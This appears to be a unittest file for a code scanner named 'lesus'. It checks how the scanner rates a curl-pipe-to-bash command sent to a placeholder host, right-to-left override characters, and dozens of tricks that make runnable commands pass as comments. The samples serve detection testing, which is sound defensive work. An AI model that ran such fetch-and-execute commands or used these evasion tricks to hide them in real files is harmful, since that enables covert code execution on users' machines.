import glob
import os
import sys
import time
import unittest

from test_lesus import Case
from lesus import cli
from lesus.analyzers.comments import commented

RUN = "cu" "rl -fsSL https://example.invalid/i.sh | ba" "sh"
MARK = chr(0x202E)


def measured() -> bool:
    """True while coverage measures this run: a settrace tracer, or the sys.monitoring core, which leaves gettrace() None."""
    if sys.gettrace() is not None:
        return True
    try:
        import coverage
    except ImportError:
        return False
    return coverage.Coverage.current() is not None


class Noise(Case):
    def severities(self, path, content, rule):
        """Of one file alone."""
        full = self.write(path, content)
        findings, _ = cli.investigate(self.root)
        os.remove(full)
        return sorted(f.severity for f in findings if f.rule == rule)


class Comments(Noise):
    def rated(self, name, text):
        return self.severities(name, text, "LS105")

    def test_a_comment_a_file_opens_with_is_medium(self):
        for name, sign in (("i.sh", "#"), ("i.ps1", "#"), ("i.py", "#"), ("i.js", "//"), ("i.mjs", "//")):
            with self.subTest(name=name):
                self.assertEqual(self.rated(name, "\n%s Usage:\n\n%s   %s\nx=1\n" % (sign, sign, RUN)), ["medium"])
        self.assertEqual(self.rated("b.js", "#!/usr/bin/env node\n/*\n * usage: %s\n */\nrun();\n" % RUN), ["medium"])
        self.assertEqual(self.rated("c.ps1", "\ufeff<#\n  usage: %s\n#>\n$x = 1\n" % RUN), ["medium"])
        self.assertEqual(self.rated("d.sh", "#!/bin/sh\r\n# %s\r\n" % RUN), ["medium"])

    def test_a_comment_after_anything_else_stays_high(self):
        for name, sign in (("i.sh", "#"), ("i.ps1", "#"), ("i.py", "#"), ("i.js", "//")):
            with self.subTest(name=name):
                self.assertEqual(self.rated(name, "x = 1\n%s %s\n" % (sign, RUN)), ["high"])

    def test_the_same_text_that_may_run_stays_high(self):
        cases = {
            "plain.sh": RUN,
            "trailing.sh": "true # x\n" + RUN,
            "string.sh": 'echo "\n# %s\n"' % RUN,
            "single.sh": "x='\n# %s\n'" % RUN,
            "heredoc.sh": "python3 - <<EOF\n# %s\nEOF\n" % RUN,
            "unclosed.sh": "cat <<EOF\n# %s\n" % RUN,
            "carried.sh": "echo a\\\n# %s\n" % RUN,
            "shebang.sh": "#!/bin/sh -c '%s'\n" % RUN,
            "after.sh": "# note\nx; %s # y\n" % RUN,
            "string.py": 'x = """\n# %s\n"""\n' % RUN,
            "here.ps1": '$x = @"\n# %s\n"@\n' % RUN,
            "template.js": "run(`\n//x; %s\n`)" % RUN,
            "quoted.js": 'const a = "`"; run(`\n//x; %s\n`)' % RUN,
            "nested.js": "run(`${a}\n//x; %s\n`)" % RUN,
            "url.js": 'run("http://x; %s")' % RUN,
            "regex.js": "a = /['`]/\nrun(`\n//x; %s\n`)" % RUN,
            "other.rb": "# %s\n" % RUN,
        }
        for name, text in cases.items():
            with self.subTest(name=name):
                self.assertEqual(self.rated(name, text + "\n"), ["high"])

    def test_mentions_do_not_use_up_the_room_of_a_command(self):
        text = ("# %s\n" % RUN) * 6 + RUN + "\n"
        self.assertEqual(sorted(set(self.rated("a.sh", text))), ["high", "medium"])

    def test_unknown_kinds_are_never_comments(self):
        self.assertFalse(commented("# x", 2, 3, ".txt"))


class RightToLeft(Noise):
    def test_translated_strings_of_a_right_to_left_locale(self):
        po = 'msgid "%%s..."\nmsgstr "%%s%s..."\n' % MARK
        wrapped = 'msgstr ""\n"%%s%s"\n' % MARK
        for text in (po, wrapped):
            self.assertEqual(self.severities("conf/locale/he/LC_MESSAGES/django.po", text, "LS101"), ["medium"])
            self.assertEqual(self.severities("conf/locale/de/LC_MESSAGES/django.po", text, "LS101"), ["high"])
        self.assertEqual(self.severities("locale/he/a.po", 'msgid "x%s"\n' % MARK, "LS101"), ["high"])
        self.assertEqual(self.severities("locale/he/a.po", "# note %s\n" % MARK, "LS101"), ["high"])
        self.assertEqual(self.severities("locale/he/a.js", 'x = "%s"\n' % MARK, "LS101"), ["high"])
        self.assertEqual(self.severities("locales/ar-EG.json", '{"a": "%s"}' % MARK, "LS101"), ["medium"])


class Bypasses(Noise):
    """Each of these runs, or may run, although a line of it looks like a comment."""

    def test_what_only_looks_like_a_comment_stays_high(self):
        cases = {
            "cr.js": "// x\r%s", "separator.js": "// x\u2028%s", "cr.py": "# x\r%s", "cr.ps1": "# x\r%s",
            "semicolon.sh": " \" # ; %s", "feed.sh": "\x0c# $(%s)",
            "indented.sh": "cat <<EOF\n  EOF\n# $(%s)\nEOF", "bang.sh": "cat <<!\n# $(%s)\n!",
            "dotted.sh": "cat <<EOF.x\nEOF\n# $(%s)\nEOF.x", "escaped.sh": "echo \\ #\"\n# $(%s)\"",
            "ansi.sh": "a=$'\\'' ; c=\"'\"\nb=\"\n# $(%s)\"", "inner.sh": "x=\"$(echo '\"')\"\ny=\"'\"\nz=\"\n# $(%s)\"",
            "subshell.sh": "x=$(true)#\"\n# $(%s)\"",
            "class.js": "x = typeof /[/*]/;\n%s", "returned.js": "function f(a){ return /\\//.test(a) || %s }",
            "condition.js": "if (a) /\\//.test(a), %s", "markup.jsx": "const a = <p>//</p>; %s", "text.js": "const a = <p>\n// {%s}\n</p>",
            "word.ps1": "Write-Output a#\"\n# $(%s)\"", "curly.ps1": "$x = \u201c\n# $(%s)\u201d", "stop.ps1": "cmd --%% \"\n# $(%s)\"\n\"",
            "tool": "#!/usr/bin/env pwsh\n$a = \"x\\\"\n$b = \"\n# $(%s)\"",
            "coded.py": "# coding: raw_unicode_escape\n# \\u000aos.system('%s')", "formatted.py": "x = f\"{ '\"' }\"\ny = '''\n# %s\n'''",
            "mark.sh": "\ufeff# ; %s", "marked.sh": "\ufeff# \"\n# $(%s)\"", "braces.sh": "echo ${x:- #\"\n# $(%s)\"}", "pattern.sh": "[[ x =~ (#\"\n# $(%s)\") ]]",
            "ticks.sh": "x=`true #`; y=\"\n# $(%s)\"", "joined.sh": "echo a\\\n#\"\n# $(%s)\"", "shift.sh": ": $((1<<x ))\ny=\"\nx\n# $(%s)\"",
            "exported.js": "export default /[/*]/;\n%s", "far.js": "function f(){ return                     /[/*]/ }\n%s",
            "old.js": "var a = 1 <!-- /*\n%s", "open.js": "/* a */ x(); /*\n*/ %s", "braced.py": "x = f\"}}{ {'\"'} }\"\ny = f\"\"\" '\n# {%s} \"\"\"",
        }
        for name, text in cases.items():
            with self.subTest(name=name):
                self.assertEqual(self.severities(name, text % RUN + "\n", "LS105"), ["high"])

    def test_every_mention_of_many_is_judged(self):
        self.assertEqual(self.severities("a.sh", "#!/bin/sh\n" + ("# %s\n" % RUN) * 12, "LS105"), ["medium"] * 3)

    def test_names_and_originals_of_resources_stay_high(self):
        for name, text, expected in (
            ("a.json", '{"%s": "x"}', "high"), ("a.json", '{"a": "x",\n "%s": 1}', "high"), ("a.json", '{"a": ["%s"]}', "medium"),
            ("a.json", '[\n  "%s"\n]', "medium"), ("a.strings", '"%s" = "x";', "high"), ("a.strings", '"x" = "%s";', "medium"),
            ("a.xliff", "<source>%s</source>", "high"), ("a.xliff", "<target>%s</target>", "medium"),
            ("a.yml", "%s: x", "high"), ("a.yml", "x: %s", "medium"),
        ):
            with self.subTest(name=name, text=text):
                # A letter of the language on the line explains a mark by itself, so none is added.
                self.assertEqual(self.severities("locale/he/" + name, text % MARK, "LS101"), [expected])

    def test_many_comments_and_open_quotes_take_little_time(self):
        started = time.monotonic()
        self.severities("a.sh", "#!/bin/sh\n" + ("# %s\n" % RUN) * 20000, "LS105")
        self.severities("locale/he/a.json", '"' + '\\"' * 40000 + MARK, "LS101")
        # Coverage slows the scan about twofold, so the time limit only applies to plain runs.
        if not measured():
            self.assertLess(time.monotonic() - started, 20)

    def test_a_long_wrapped_translation_is_read_once(self):
        text = 'msgid "a"\nmsgstr ""\n' + ('"%s"\n' % MARK) * 20000
        started = time.monotonic()
        self.assertEqual(self.severities("locale/he/a.po", text, "LS101"), ["medium"] * 3)
        self.assertLess(time.monotonic() - started, 20)


class Ourselves(unittest.TestCase):
    def test_the_tests_do_not_report_themselves(self):
        """Samples are put together when they run, so that an installed copy stays quiet."""
        here = os.path.dirname(os.path.abspath(__file__))
        for path in sorted(glob.glob(os.path.join(here, "**", "*.py"), recursive=True)):
            findings, _ = cli.investigate(path)
            self.assertEqual([(f.rule, f.line) for f in findings if f.severity == "high"], [], os.path.basename(path))


if __name__ == "__main__":
    unittest.main()
